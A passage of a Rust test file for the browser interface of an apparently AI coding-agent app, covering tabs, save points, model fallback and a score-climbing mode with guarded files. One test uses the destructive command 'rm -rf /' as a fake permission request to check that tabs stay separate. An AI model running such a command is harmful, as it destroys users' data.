    let ui = root.join("ui");
    let html = fs::read_to_string(ui.join("index.html"))
        .unwrap()
        .replacen(
            "<head>",
            &format!("<head><meta http-equiv=\"Content-Security-Policy\" content=\"{policy}\">"),
            1,
        )
        .replace(
            r#"<script src="app.js"></script>"#,
            r#"<script src="stub.js"></script><script src="app.js"></script><script src="scenario.js"></script>"#,
        );
    let stub = format!(
        "window.breaches = [];\ndocument.addEventListener('securitypolicyviolation', (e) => window.breaches.push(e.violatedDirective + ' ' + e.blockedURI));\n{STUB}"
    );
    let run = format!(
        r#"(async () => {{
  let out;
  try {{ if (!window.keepHome) leaveHome(); out = await (async () => {{ {scenario} }})(); }} catch (problem) {{ out = {{ failed: String(problem && problem.stack || problem) }}; }}
  await new Promise((done) => setTimeout(done, 300));
  const result = document.createElement("script");
  result.id = "result";
  result.type = "application/json";
  result.textContent = JSON.stringify({{ out: out === undefined ? null : out, breaches: window.breaches }});
  document.body.append(result);
}})();"#
    );
    let listener = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    let address = format!("http://{}/page.html", listener.local_addr().unwrap());
    std::thread::spawn(move || {
        for stream in listener.incoming() {
            let Ok(mut stream) = stream else { return };
            let mut line = String::new();
            let mut reader = BufReader::new(stream.try_clone().unwrap());
            if reader.read_line(&mut line).is_err() {
                continue;
            }
            loop {
                let mut header = String::new();
                if reader.read_line(&mut header).is_err() || header.trim().is_empty() {
                    break;
                }
            }
            let path = line.split_whitespace().nth(1).unwrap_or("/").to_string();
            let path = path
                .split('?')
                .next()
                .unwrap_or("/")
                .trim_start_matches('/');
            let body: Option<Vec<u8>> = match path {
                "page.html" => Some(html.clone().into_bytes()),
                "stub.js" => Some(stub.clone().into_bytes()),
                "scenario.js" => Some(run.clone().into_bytes()),
                other if !other.contains("..") => fs::read(ui.join(other)).ok(),
                _ => None,
            };
            let kind = match path.rsplit('.').next() {
                Some("html") => "text/html",
                Some("js") => "text/javascript",
                Some("css") => "text/css",
                Some("svg") => "image/svg+xml",
                Some("woff2") => "font/woff2",
                _ => "application/octet-stream",
            };
            let head = match &body {
                Some(body) => format!(
                    "HTTP/1.1 200 OK\r\ncontent-type: {kind}\r\ncontent-length: {}\r\nconnection: close\r\n\r\n",
                    body.len()
                ),
                None => "HTTP/1.1 404 Not Found\r\ncontent-length: 0\r\nconnection: close\r\n\r\n".to_string(),
            };
            let _ = stream.write_all(head.as_bytes());
            if let Some(body) = body {
                let _ = stream.write_all(&body);
            }
        }
    });
    let dir = tempfile::tempdir().unwrap();
    let (dom, stderr) = dump_dom(&browser, &address, &[], dir.path());
    let open = r#"<script id="result" type="application/json">"#;
    let from = dom
        .find(open)
        .unwrap_or_else(|| panic!("the page gave no result: {stderr}"))
        + open.len();
    let to = from + dom[from..].find("</script>").unwrap();
    Some(serde_json::from_str(&dom[from..to]).unwrap())
}

#[test]
fn the_window_runs_whole_under_its_content_policy() {
    let Some(result) = under_policy(
        r##"
        // what the window draws: the first-run card, a reply with a link and code,
        // a pasted picture, the menus and the side panel
        await settle();
        await begin("hello");
        emit("ibexx-text", { text: "See [the docs](https://example.com) and `code`:\n\n```\nfn main() {}\n```" });
        await tick();
        pasted = [{ url: "data:image/png;base64,iVBORw0KGgo=", data: "iVBORw0KGgo=" }];
        showPasted();
        document.getElementById("model-button").click();
        await tick();
        return document.querySelectorAll("img").length;
        "##,
    ) else {
        return;
    };
    assert!(result["out"].get("failed").is_none(), "{result}");
    assert_eq!(result["breaches"], serde_json::json!([]), "{result}");
}

/// How long the page takes to show a long reply that comes in 2,000 pieces.
/// Run by hand: `cargo test --test app_ui -- --ignored --nocapture time_a_long_reply`
#[test]
#[ignore]
fn time_a_long_reply_in_the_window() {
    let Some(result) = page(
        r##"
        await begin("write a lot");
        const began = performance.now();
        for (let n = 0; n < 2000; n++) emit("ibexx-text", n % 40 === 39 ? "word.\n\n" : "word " + n + " ");
        await frame();
        const took = performance.now() - began;
        return { took, shown: document.querySelector(".reply.live").textContent.length };
        "##,
    ) else {
        return;
    };
    println!(
        "2000 pieces shown in {} ms ({} characters)",
        result["took"], result["shown"]
    );
}

#[test]
fn streamed_text_is_shown_where_no_frame_is_drawn() {
    // a window out of sight draws no frames, and some test browsers draw none
    let Some(result) = page(
        r##"
        window.requestAnimationFrame = () => 0;
        await begin("write");
        emit("ibexx-text", "words that must show");
        await new Promise((done) => setTimeout(done, 300));
        return document.querySelector(".reply.live").textContent;
        "##,
    ) else {
        return;
    };
    assert_eq!(result, "words that must show");
}

#[test]
fn the_folder_itself_is_named_by_the_verb_alone_and_a_save_point_shows_while_it_is_made() {
    let Some(result) = page(
        r##"
        await begin("what is here?");
        emit("ibexx-saving", true);
        await tick();
        const saving = document.querySelector("#transcript .saving")?.textContent || null;
        emit("ibexx-saving", false);
        await tick();
        const after = document.querySelectorAll("#transcript .saving").length;
        emit("ibexx-event", { type: "model_response", text: null,
          tool_calls: [{ id: "c1", name: "list_dir", args: { path: "." } }, { id: "c2", name: "list_dir", args: { path: "src" } }],
          usage: { input_tokens: 10, output_tokens: 5 } });
        await tick();
        const targets = [...document.querySelectorAll("#transcript li.step .target")].map((one) => one.textContent);
        return { saving, after, targets };
        "##,
    ) else {
        return;
    };
    assert_eq!(result["saving"], "Making a save point…");
    assert_eq!(
        result["after"], 0,
        "the line stayed after the save point was made"
    );
    assert_eq!(
        result["targets"],
        serde_json::json!(["", "src"]),
        "the folder itself was shown as a dot"
    );
}

#[test]
fn closing_while_the_agent_works_asks_first_and_esc_keeps_it_working() {
    let Some(result) = page(
        r##"
        const card = document.getElementById("closing");
        const before = card.hidden;
        emit("ibexx-close-asked", null);
        await tick();
        const asked = !card.hidden;
        press(document, "Escape");
        await tick();
        const kept = card.hidden && made("close_anyway").length === 0;
        emit("ibexx-close-asked", null);
        await tick();
        document.getElementById("closing-go").click();
        await tick();
        return { before, asked, kept, closed: made("close_anyway").length };
        "##,
    ) else {
        return;
    };
    assert_eq!(result["before"], true);
    assert_eq!(
        result["asked"], true,
        "a close during work was not asked about"
    );
    assert_eq!(result["kept"], true, "Esc closed the window");
    assert_eq!(result["closed"], 1);
}

#[test]
fn a_folder_too_big_for_save_points_is_said_in_basecamp_and_not_in_the_conversation() {
    let Some(result) = page(
        r##"
        await begin("tidy the desktop");
        emit("ibexx-event", { type: "save_points_off", files: 31583 });
        emit("ibexx-event", { type: "save_points_off", files: 31583 });
        await tick();
        document.querySelector('.part[data-part="history"]').click();
        await tick();
        return {
          // in the conversation it stayed in sight for the whole session
          chat: document.getElementById("transcript").textContent.includes("Save points"),
          saves: [...document.querySelectorAll("#p-saves li")].map((one) => one.textContent),
          foot: document.getElementById("session").textContent,
        };
        "##,
    ) else {
        return;
    };
    assert_eq!(result["chat"], false);
    assert_eq!(
        result["saves"],
        serde_json::json!([
            "Off here: 31,583 files, more than 20,000. A .gitignore can leave some out."
        ])
    );
    assert_eq!(result["foot"], "Save points off");
}

#[test]
fn every_session_call_names_the_tab_and_news_of_another_tab_is_not_shown() {
    let Some(result) = page(
        r##"
        await begin("first message");
        const box = document.getElementById("message");
        box.value = "a note";
        press(box, "Enter");
        await tick();
        document.getElementById("go").click();
        await tick();
        // another tab's news: none of it lands in this one
        emit("ibexx-text", { tab: 7, value: "words of another tab" });
        emit("ibexx-event", { tab: 7, type: "model_response", text: "another tab's reply", tool_calls: [], usage: { input_tokens: 1, output_tokens: 1 } });
        emit("ibexx-ask", { tab: 7, id: 9, tool: "shell", effect: "irreversible", detail: "rm -rf /", forever: null, session: "commands" });
        emit("ibexx-finished", { tab: 7, text: null, stop: "done", turns: 1, error: null, next: null, unread: null });
        await frame();
        const shown = document.getElementById("transcript").textContent;
        const leaked = shown.includes("another tab") || document.querySelector(".ask") !== null;
        // this tab's own news is shown
        emit("ibexx-text", { tab: 0, value: "this tab's words" });
        await frame();
        const own = document.getElementById("transcript").textContent.includes("this tab's words");
        // another tab working in the same folder: this message waits, and says so
        emit("ibexx-waiting", { tab: 0, on: 2 });
        await tick();
        const waiting = document.querySelector("#transcript .saving")?.textContent || null;
        return { tabs: [...tabsOf("send"), ...tabsOf("note"), ...tabsOf("stop")], leaked, own, waiting, busy };
        "##,
    ) else {
        return;
    };
    assert_eq!(
        result["tabs"],
        serde_json::json!([0, 0, 0]),
        "a session call did not name its tab"
    );
    assert_eq!(
        result["leaked"], false,
        "another tab's news was shown in this one"
    );
    assert_eq!(result["own"], true);
    assert_eq!(
        result["waiting"],
        "Waiting for the other tab working in this folder"
    );
    assert_eq!(
        result["busy"], true,
        "another tab finishing ended this one's work"
    );
}

#[test]
fn a_tab_in_the_background_keeps_working_and_its_news_waits_in_its_own_pane() {
    let Some(result) = page(
        r##"
        // the first tab starts work
        await begin("first tab's work");
        // a second tab, from the + button, on screen now
        document.getElementById("fresh").click();
        await tick();
        const strip = () => [...document.querySelectorAll("#tab-list .tab")].map((tab) => ({ id: tab.dataset.tab, on: tab.classList.contains("on"),
          kind: ["working", "asking", "done"].find((kind) => tab.classList.contains(kind)) || "", title: tab.querySelector(".title").textContent }));
        const two = strip();
        await begin("second tab's work");
        const sentTo = tabsOf("send");
        // the first tab's news, while the second is on screen
        emit("ibexx-event", { tab: 0, type: "model_response", text: "first tab's reply", tool_calls: [], usage: { input_tokens: 50000, output_tokens: 10 } });
        emit("ibexx-finished", { tab: 0, text: "first tab's reply", stop: "done", turns: 1, error: null, next: null, unread: null });
        await frame();
        const panes = [...document.querySelectorAll("#transcript .tab-pane")];
        const shownPane = panes.find((pane) => pane.classList.contains("on"));
        const onScreen = shownPane.textContent;
        const meter = document.getElementById("context").textContent;
        const afterNews = strip();
        // a question in the background marks its tab
        emit("ibexx-event", { tab: 1, type: "model_response", text: null, tool_calls: [{ id: "c1", name: "shell", args: { command: "ls" } }], usage: { input_tokens: 10, output_tokens: 1 } });
        // back to the first tab: its reply is there
        document.querySelector('#tab-list .tab[data-tab="0"]').click();
        await tick();
        const back = { text: panes.find((pane) => pane.classList.contains("on")).textContent.includes("first tab's reply"), busy };
        emit("ibexx-ask", { tab: 1, id: 4, tool: "shell", effect: "irreversible", detail: "ls", forever: null, session: "commands" });
        await tick();
        const asking = strip().find((tab) => tab.id === "1").kind;
        return { two, sentTo, onScreen, meter, afterNews, back, asking };
        "##,
    ) else {
        return;
    };
    assert_eq!(result["two"].as_array().unwrap().len(), 2);
    assert_eq!(
        result["two"][1]["on"], true,
        "the new tab was not put on screen"
    );
    assert_eq!(result["sentTo"], serde_json::json!([0, 1]));
    assert!(
        !result["onScreen"]
            .as_str()
            .unwrap()
            .contains("first tab's reply"),
        "the background tab's reply was drawn on screen"
    );
    assert_eq!(
        result["meter"], "0%",
        "the background tab's numbers took over the header"
    );
    assert_eq!(result["afterNews"][0]["kind"], "done");
    assert_eq!(result["afterNews"][0]["title"], "first tab's work");
    assert_eq!(result["afterNews"][1]["kind"], "working");
    assert_eq!(result["back"]["text"], true, "the reply was lost");
    assert_eq!(result["back"]["busy"], false);
    assert_eq!(
        result["asking"], "asking",
        "a tab waiting for an answer was not marked"
    );
}

#[test]
fn a_working_tab_closes_on_a_second_press_and_the_last_tab_starts_over() {
    let Some(result) = page(
        r##"
        document.getElementById("fresh").click();
        await tick();
        await begin("work in the second tab");
        const closeOf = (id) => document.querySelector(`#tab-list .tab[data-tab="${id}"] .tab-close`);
        closeOf(1).click();
        await tick();
        const afterOne = { tabs: document.querySelectorAll("#tab-list .tab").length, closed: made("close_tab").length };
        closeOf(1).click();
        await tick();
        const afterTwo = { tabs: document.querySelectorAll("#tab-list .tab").length, closed: tabsOf("close_tab"), on: document.querySelector("#tab-list .tab.on").dataset.tab };
        // the last tab is not left empty: a new one takes its place
        closeOf(0).click();
        for (let n = 0; n < 4; n++) await tick();
        const last = { tabs: document.querySelectorAll("#tab-list .tab").length, closed: tabsOf("close_tab"), on: document.querySelector("#tab-list .tab.on").dataset.tab,
          turns: document.querySelectorAll("#transcript .tab-pane.on .turn").length };
        // and the keys: Ctrl+T a new tab, Ctrl+Tab the next
        press(document, "t", { ctrlKey: true });
        await tick();
        press(document, "Tab", { ctrlKey: true });
        await tick();
        const keys = { tabs: document.querySelectorAll("#tab-list .tab").length, on: document.querySelector("#tab-list .tab.on").dataset.tab };
        return { afterOne, afterTwo, last, keys };
        "##,
    ) else {
        return;
    };
    assert_eq!(
        result["afterOne"]["tabs"], 2,
        "a working tab closed on the first press"
    );
    assert_eq!(result["afterOne"]["closed"], 0);
    assert_eq!(result["afterTwo"]["tabs"], 1);
    assert_eq!(result["afterTwo"]["closed"], serde_json::json!([1]));
    assert_eq!(result["afterTwo"]["on"], "0");
    assert_eq!(result["last"]["tabs"], 1, "the last tab went");
    assert_eq!(result["last"]["closed"], serde_json::json!([1, 0]));
    assert_eq!(result["last"]["turns"], 0, "the new tab is not empty");
    let started_over = result["last"]["on"].as_str().unwrap().to_string();
    assert!(
        started_over != "0" && started_over != "1",
        "the tab that took the last one's place has a closed tab's number: {started_over}"
    );
    assert_eq!(result["keys"]["tabs"], 2);
    assert_eq!(
        result["keys"]["on"], started_over,
        "Ctrl+Tab did not go to the next tab"
    );
}

#[test]
fn what_a_closed_tabs_work_still_sends_does_not_land_in_the_tab_that_took_its_place() {
    let Some(result) = page(
        r##"
        // the only tab is at work, and is closed: the first press warns, the second closes
        await begin("the old tab's work");
        const closeOf = (id) => document.querySelector(`#tab-list .tab[data-tab="${id}"] .tab-close`);
        closeOf(0).click();
        await tick();
        closeOf(0).click();
        for (let n = 0; n < 4; n++) await tick();
        const now = document.querySelector("#tab-list .tab.on").dataset.tab;
        // a message in the tab that took its place, while the old work is still at its last step
        await begin("the new tab's work");
        const sentTo = tabsOf("send");
        // the old work ends: its reply and its end come in under the closed tab's number
        emit("ibexx-event", { tab: 0, type: "model_response", text: "the old tab's reply", tool_calls: [], usage: { input_tokens: 50, output_tokens: 10 } });
        emit("ibexx-finished", { tab: 0, text: "the old tab's reply", stop: "stopped", turns: 1, error: null, next: null, unread: null });
        await frame();
        const pane = document.querySelector("#transcript .tab-pane.on");
        return { now, sentTo, text: pane.textContent, busy, strip: document.querySelector("#tab-list .tab.on").className,
          stopped: made("stop").length, fresh: made("new_conversation").length };
        "##,
    ) else {
        return;
    };
    let now = result["now"].as_str().unwrap();
    assert_ne!(now, "0", "the new tab has the closed tab's number");
    // the engine keeps a folder for one tab at a time by the tab's number: under a number of
    // its own, the new tab's message waits for the old work to be over
    assert_eq!(
        result["sentTo"],
        serde_json::json!([0, now.parse::<u64>().unwrap()])
    );
    let text = result["text"].as_str().unwrap();
    assert!(text.contains("the new tab's work"), "{text}");
    assert!(
        !text.contains("the old tab's reply") && !text.contains("the old tab's work"),
        "the closed tab's work wrote into the new conversation: {text}"
    );
    assert_eq!(
        result["busy"], true,
        "the end of the closed tab's work ended the new tab's message"
    );
    assert!(
        result["strip"].as_str().unwrap().contains("working"),
        "{}",
        result["strip"]
    );
}

#[test]
fn every_verdict_of_a_climbs_tries_reads_on_one_line() {
    let Some(result) = page(
        r##"
        const box = document.getElementById("message");
        pickMode("Climb");
        box.value = "Raise the number";
        document.getElementById("climb-score").value = "cat value.txt";
        press(box, "Enter");
        for (let n = 0; n < 6; n++) await tick();
        emit("ibexx-climb", { tab: 0, type: "start", score: { value: 5, runs: [5], ms: 3 } });
        const verdicts = ["kept", "rejected", "no_change", "no_score", "tampered"];
        verdicts.forEach((verdict, n) => emit("ibexx-climb", { tab: 0, type: "attempt", attempt: n + 1, verdict, note: "changed a guarded path: score.py", score: verdict === "kept" ? { value: 7, runs: [7], ms: 2 } : null }));
        await frame();
        const cells = [...document.querySelectorAll("#transcript .attempts .verdict")].slice(1);
        // the lines the words were set on: a cell is as high as its row, whatever it holds
        const lines = (cell) => {
          const words = document.createRange();
          words.selectNodeContents(cell);
          return new Set([...words.getClientRects()].map((rect) => Math.round(rect.top))).size;
        };
        return cells.map((cell) => [cell.textContent, lines(cell) === 1]);
        "##,
    ) else {
        return;
    };
    // in 120 pixels the longest broke in two, under a row that read on one line
    assert_eq!(
        result,
        serde_json::json!([
            ["kept", true],
            ["not better", true],
            ["no change", true],
            ["no score", true],
            ["touched a guarded file", true]
        ])
    );
}

#[test]
fn a_climb_is_asked_for_in_the_message_box_runs_in_the_engine_and_its_tries_come_in_as_they_are_made(
) {
    let Some(result) = page(
        r##"
        const box = document.getElementById("message");
        const score = document.getElementById("climb-score");
        pickMode("Climb");
        box.value = "Raise the number";
        score.value = "cat value.txt";
        press(box, "Enter");
        for (let n = 0; n < 6; n++) await tick();
        const asked = made("start_climb");
        const tab = tabsOf("start_climb");
        const working = busy;
        // asked for once: the next message is a message again
        const after = { mode: document.getElementById("mode-name").textContent, line: document.getElementById("climb-line").hidden, box: box.value };
        emit("ibexx-climb", { tab: 0, type: "start", score: { value: 5, runs: [5], ms: 3 } });
        emit("ibexx-climb", { tab: 0, type: "attempt", attempt: 1, verdict: "kept", note: "raised it to 7", score: { value: 7, runs: [7], ms: 2 } });
        emit("ibexx-climb", { tab: 0, type: "attempt", attempt: 2, verdict: "rejected", note: "tried 6", score: { value: 6, runs: [6], ms: 2 } });
        emit("ibexx-finished", { tab: 0, text: "Best: attempt 1, score 7 (started at 5).\nRecord: x/climb.jsonl", stop: "done", turns: 2, error: null, next: null, unread: null });
        await frame();
        const rows = [...document.querySelectorAll("#transcript .attempts li")].map((row) => [...row.children].map((cell) => cell.textContent));
        const said = document.querySelector("#transcript .reply")?.textContent || "";
        const title = document.querySelector("#tab-list .tab.on .title").textContent;
        const idle = busy;
        // with a conversation in the tab, a climb is one more turn of it: no tab of its own,
        // the tab keeps its name, and the goal is not left in the box half written
        pickMode("Climb");
        box.value = "Raise it again";
        press(box, "Enter");
        for (let n = 0; n < 6; n++) await tick();
        const tabs = document.querySelectorAll("#tab-list .tab").length;
        const second = made("start_climb")[1];
        const climbs = document.querySelectorAll("#transcript .climb-meta").length;
        const named = document.querySelector("#tab-list .tab.on .title").textContent;
        return { asked, tab, working, after, rows, said, title, idle, tabs, second, climbs, named, both: tabsOf("start_climb"), left: box.value };
        "##,
    ) else {
        return;
    };
    assert_eq!(result["asked"][0]["task"], "Raise the number");
    assert_eq!(result["asked"][0]["score"], "cat value.txt");
    assert_eq!(result["asked"][0]["holdout"], serde_json::Value::Null);
    // nothing named hidden or read-only: nothing guarded, and nothing asked about it
    assert_eq!(result["asked"][0]["hide"], serde_json::json!([]));
    assert_eq!(result["asked"][0]["protect"], serde_json::json!([]));
    assert_eq!(result["asked"][0]["attempts"], 8);
    assert_eq!(result["asked"][0]["minutes"], serde_json::Value::Null);
    assert_eq!(result["asked"][0]["workspace"], "C:/work");
    // which way is better is not asked: higher, as the engine takes it
    assert!(result["asked"][0].get("goal").is_none());
    assert_eq!(result["tab"], serde_json::json!([0]));
    assert_eq!(result["working"], true);
    assert_eq!(
        result["after"],
        serde_json::json!({"mode": "Chat", "line": true, "box": ""})
    );
    assert_eq!(
        result["rows"],
        serde_json::json!([
            ["start", "as the folder is now", "", "5"],
            ["try 1", "raised it to 7", "kept", "7"],
            ["try 2", "tried 6", "not better", "6"]
        ])
    );
    assert!(
        result["said"]
            .as_str()
            .unwrap()
            .contains("Best: attempt 1, score 7"),
        "{}",
        result["said"]
    );
    assert_eq!(result["title"], "Climb: Raise the number");
    assert_eq!(result["idle"], false);
    assert_eq!(result["tabs"], 1);
    assert_eq!(result["climbs"], 2);
    assert_eq!(result["named"], "Climb: Raise the number");
    assert_eq!(result["both"], serde_json::json!([0, 0]));
    assert_eq!(result["second"]["task"], "Raise it again");
    assert_eq!(result["second"]["score"], "cat value.txt");
    assert_eq!(result["left"], "");
}

#[test]
fn a_model_that_fails_and_hands_over_is_said_in_the_turn() {
    let Some(result) = page(
        r##"
        await begin("hello");
        emit("ibexx-fallback", { tab: 0, from: "claude-opus-5-5", to: "claude-sonnet-5-5", why: "HTTP 529: overloaded" });
        await tick();
        return document.querySelector("#transcript .saving.off")?.textContent || null;
        "##,
    ) else {
        return;
    };
    assert_eq!(
        result,
        "Opus 5.5 failed (HTTP 529: overloaded). Sonnet 5.5 answers instead."
    );
}

#[test]
fn dropped_outputs_are_said_helpers_that_change_things_are_listed_and_an_unknown_window_shows_tokens(
) {
    let Some(result) = page(
        r##"
        await begin("work");
        emit("ibexx-event", { tab: 0, type: "pruned", outputs: 3, chars: 9000 });
        emit("ibexx-event", { tab: 0, type: "pruned", outputs: 1, chars: 500 });
        emit("ibexx-event", { tab: 0, type: "model_response", text: null, tool_calls: [{ id: "c1", name: "delegate", args: { task: "Rename the flag\nin every file" } }], usage: { input_tokens: 250000, output_tokens: 10, cache_read_tokens: 0, cache_write_tokens: 0 } });
        await tick();
        const said = [...document.querySelectorAll("#transcript .step.noted .target")].map((line) => line.textContent);
        const known = document.getElementById("context").textContent;
        // a model of another provider: no share of a window nobody here knows
        document.getElementById("model").innerHTML += '<option value="other:local-model">local</option>';
        return { said, known, helpers: camp.helpers.size, task: [...camp.helpers.values()][0]?.task, twice: [...document.querySelectorAll("[id]")].map((node) => node.id).filter((id, at, all) => all.indexOf(id) !== at) };
        "##,
    ) else {
        return;
    };
    assert_eq!(
        result["said"],
        serde_json::json!([
            "the output of 3 earlier tool calls was dropped",
            "the output of 1 earlier tool call was dropped"
        ])
    );
    assert_eq!(result["known"], "25%");
    assert_eq!(result["helpers"], 1);
    assert_eq!(result["task"], "Rename the flag");
    assert_eq!(
        result["twice"],
        serde_json::json!([]),
        "two elements share an id"
    );
}

#[test]
fn in_a_climb_an_answered_question_goes_and_the_requests_of_its_tries_are_counted() {
    let Some(result) = page(
        r##"
        pickMode("Climb");
        document.getElementById("message").value = "Raise the number";
        document.getElementById("climb-score").value = "cat value.txt";
        document.getElementById("go").click();
        for (let n = 0; n < 6; n++) await tick();
        // a try asks before a command, and the person answers
        emit("ibexx-ask", { tab: 0, id: 3, tool: "shell", effect: "irreversible", detail: "python train.py", forever: null });
        await settle();
        const asked = document.querySelectorAll("#transcript .ask").length;
        emit("ibexx-event", { tab: 0, type: "gate_decision", call_id: "c1", tool: "shell", effect: "irreversible", decision: "approved" });
        await tick();
        const after = document.querySelectorAll("#transcript .ask").length;
        // a request of the try: counted in the session's figures
        emit("ibexx-event", { tab: 0, type: "model_response", text: null, tool_calls: [], usage: { input_tokens: 12000, output_tokens: 300, cache_read_tokens: 0, cache_write_tokens: 0 } });
        await tick();
        return { asked, after, tokensIn: document.getElementById("tokens-in").textContent, cost: document.getElementById("p-cost").textContent };
        "##,
    ) else {
        return;
    };
    assert_eq!(result["asked"], 1);
    assert_eq!(
        result["after"], 0,
        "the question stayed after it was answered"
    );
    assert_ne!(result["tokensIn"], "0");
    assert_ne!(result["cost"], "$0.0000");
}

#[test]
fn a_climb_shows_the_try_that_is_running_and_takes_a_note_for_the_rest_of_it() {
    let Some(result) = page(
        r##"
        const box = document.getElementById("message");
        const rows = () => [...document.querySelectorAll("#transcript .attempts li")].map((row) => [row.className, ...[...row.children].map((cell) => cell.textContent)]);
        const steps = () => [...document.querySelectorAll("#transcript .steps:not(.said) .step")].map((line) => [line.querySelector(".verb").textContent, line.querySelector(".target").textContent, line.querySelector(".took").textContent]);
        const notes = () => [...document.querySelectorAll("#transcript .steps.said .step")].map((line) => [line.querySelector(".target").textContent, line.querySelector(".took").textContent]);
        const event = (payload) => emit("ibexx-event", { tab: 0, ...payload });
        pickMode("Climb");
        box.value = "Raise the number";
        document.getElementById("climb-score").value = "cat value.txt";
        press(box, "Enter");
        for (let n = 0; n < 6; n++) await tick();
        // while it climbs, what is typed is a note for the climb
        const hint = box.placeholder;
        emit("ibexx-climb", { tab: 0, type: "start", score: { value: 5, runs: [5], ms: 3 } });
        emit("ibexx-climb", { tab: 0, type: "trying", attempt: 1 });
        const begun = rows();
        // the try's steps come in as a message's do
        event({ type: "model_response", text: null, tool_calls: [{ id: "c1", name: "read_file", args: { path: "value.txt" } }, { id: "c2", name: "set_plan", args: { goal: "Raise it", steps: [{ text: "Read the value", state: "doing" }] } }], usage: { input_tokens: 100, output_tokens: 10, cache_read_tokens: 0, cache_write_tokens: 0 } });
        event({ type: "tool_result", call_id: "c1", tool: "read_file", ok: true, output: "5", ms: 41 });
        emit("ibexx-status", { tab: 0, goal: "Raise it", steps: [{ text: "Read the value", state: "doing", ms: 0 }], behind: 0, finished: false });
        const working = { steps: steps(), plan: document.getElementById("panel").textContent.includes("Read the value") };
        // a note while the try runs: it stays above the tries, and is read when the agent takes it in
        box.value = "keep it under 10";
        press(box, "Enter");
        for (let n = 0; n < 4; n++) await tick();
        const queued = notes();
        event({ type: "user_message", text: "keep it under 10", pictures: 0 });
        const read = notes();
        event({ type: "model_response", text: "Raised it to 7.", tool_calls: [], usage: { input_tokens: 120, output_tokens: 8, cache_read_tokens: 0, cache_write_tokens: 0 } });
        // the try is over: its row says what became of it, and its steps make way
        emit("ibexx-climb", { tab: 0, type: "attempt", attempt: 1, verdict: "kept", note: "Raised it to 7.", score: { value: 7, runs: [7], ms: 2 } });
        const over = { rows: rows(), steps: steps(), notes: notes(), replies: document.querySelectorAll("#transcript .reply").length };
        emit("ibexx-climb", { tab: 0, type: "trying", attempt: 2 });
        event({ type: "model_response", text: null, tool_calls: [{ id: "c3", name: "edit_file", args: { path: "value.txt" } }], usage: { input_tokens: 90, output_tokens: 6, cache_read_tokens: 0, cache_write_tokens: 0 } });
        const next = { rows: rows(), steps: steps() };
        // where the lists stand in the turn: what was said, then the tries, then the steps
        const order = [...document.querySelector("#transcript .attempts").parentElement.children].map((part) => part.className).filter((name) => /steps|attempts|climb-meta/.test(name));
        // a note no try took in comes back to the box when the climb is over
        box.value = "and add a test";
        press(box, "Enter");
        for (let n = 0; n < 4; n++) await tick();
        emit("ibexx-climb", { tab: 0, type: "attempt", attempt: 2, verdict: "rejected", note: "tried 6", score: { value: 6, runs: [6], ms: 2 } });
        emit("ibexx-finished", { tab: 0, text: "Best: attempt 1, score 7 (started at 5).", stop: "done", turns: 2, error: null, next: null, unread: "and add a test" });
        await frame();
        return { hint, begun, working, queued, read, over, next, order, sent: made("note"), back: box.value, last: notes(), ended: rows() };
        "##,
    ) else {
        return;
    };
    assert_eq!(result["hint"], "Add a note for this climb");
    // the running try has a row of its own before the engine has a verdict
    assert_eq!(
        result["begun"],
        serde_json::json!([
            ["start", "start", "as the folder is now", "", "5"],
            ["now", "try 1", "working", "", ""]
        ])
    );
    assert_eq!(
        result["working"],
        serde_json::json!({"steps": [["Read", "value.txt", "41 ms"]], "plan": true})
    );
    assert_eq!(
        result["queued"],
        serde_json::json!([["keep it under 10", "Queued"]])
    );
    assert_eq!(
        result["read"],
        serde_json::json!([["keep it under 10", "Read"]])
    );
    assert_eq!(result["sent"][0]["text"], "keep it under 10");
    // one row for the try, not two; its steps and its closing words are gone, the note stays
    assert_eq!(
        result["over"],
        serde_json::json!({
            "rows": [["start", "start", "as the folder is now", "", "5"], ["", "try 1", "Raised it to 7.", "kept", "7"]],
            "steps": [],
            "notes": [["keep it under 10", "Read"]],
            "replies": 0
        })
    );
    assert_eq!(
        result["next"]["rows"][2],
        serde_json::json!(["now", "try 2", "working", "", ""])
    );
    assert_eq!(
        result["next"]["steps"],
        serde_json::json!([["Edited", "value.txt", ""]])
    );
    assert_eq!(
        result["order"],
        serde_json::json!(["climb-meta", "steps said", "attempts", "steps"])
    );
    // the note nobody read is said so, and is back in the box
    assert_eq!(result["back"], "and add a test");
    assert_eq!(
        result["last"],
        serde_json::json!([["keep it under 10", "Read"], ["and add a test", "Not read"]])
    );
    assert_eq!(
        result["ended"].as_array().unwrap().len(),
        3,
        "{}",
        result["ended"]
    );
}

#[test]
fn a_climb_names_files_its_tries_may_not_change_and_a_name_not_in_the_folder_starts_nothing() {
    let Some(result) = page(
        r##"
        // the engine looks for each name in the folder
        replies.climb_guard = (asked) => {
          const missing = asked.protect.find((path) => path !== "score.py" && path !== "tests/");
          if (missing) throw `Read-only file ${missing} is not in this folder.`;
        };
        const box = document.getElementById("message");
        const guarded = document.getElementById("climb-protect");
        const extra = document.getElementById("climb-extra");
        pickMode("Climb");
        // what is not needed for every climb is behind the arrow
        const tucked = extra.hidden;
        document.getElementById("climb-more").click();
        const opened = !extra.hidden;
        document.getElementById("climb-more").click();
        box.value = "Raise the number";
        document.getElementById("climb-score").value = "python score.py";
        guarded.value = "scor.py";
        press(box, "Enter");
        for (let n = 0; n < 4; n++) await tick();
        const refused = {
          said: document.getElementById("climb-problem").textContent,
          kept: box.value === "Raise the number" && guarded.value === "scor.py",
          started: made("start_climb").length,
          // the field the problem is about is brought out from behind the arrow
          shown: !extra.hidden,
        };
        // as typed: spaces, and nothing between two commas
        guarded.value = " score.py , tests/ ,, ";
        press(box, "Enter");
        // a second press while the engine is asked starts nothing more
        press(box, "Enter");
        for (let n = 0; n < 6; n++) await tick();
        return { tucked, opened, refused, checked: made("climb_guard"), asked: made("start_climb"), meta: document.querySelector("#transcript .climb-meta")?.textContent || "", climbs: document.querySelectorAll("#transcript .climb-meta").length, off: document.querySelectorAll("#transcript .climb-meta .off").length };
        "##,
    ) else {
        return;
    };
    assert_eq!(result["tucked"], true);
    assert_eq!(result["opened"], true);
    assert_eq!(
        result["refused"],
        serde_json::json!({"said": "Read-only file scor.py is not in this folder.", "kept": true, "started": 0, "shown": true})
    );
    assert_eq!(
        result["checked"][1],
        serde_json::json!({"workspace": "C:/work", "hide": [], "protect": ["score.py", "tests/"]})
    );
    assert_eq!(result["checked"].as_array().unwrap().len(), 2, "{result}");
    assert_eq!(result["asked"].as_array().unwrap().len(), 1, "{result}");
    assert_eq!(
        result["asked"][0]["protect"],
        serde_json::json!(["score.py", "tests/"])
    );
    assert_eq!(result["climbs"], 1);
    assert!(
        result["meta"]
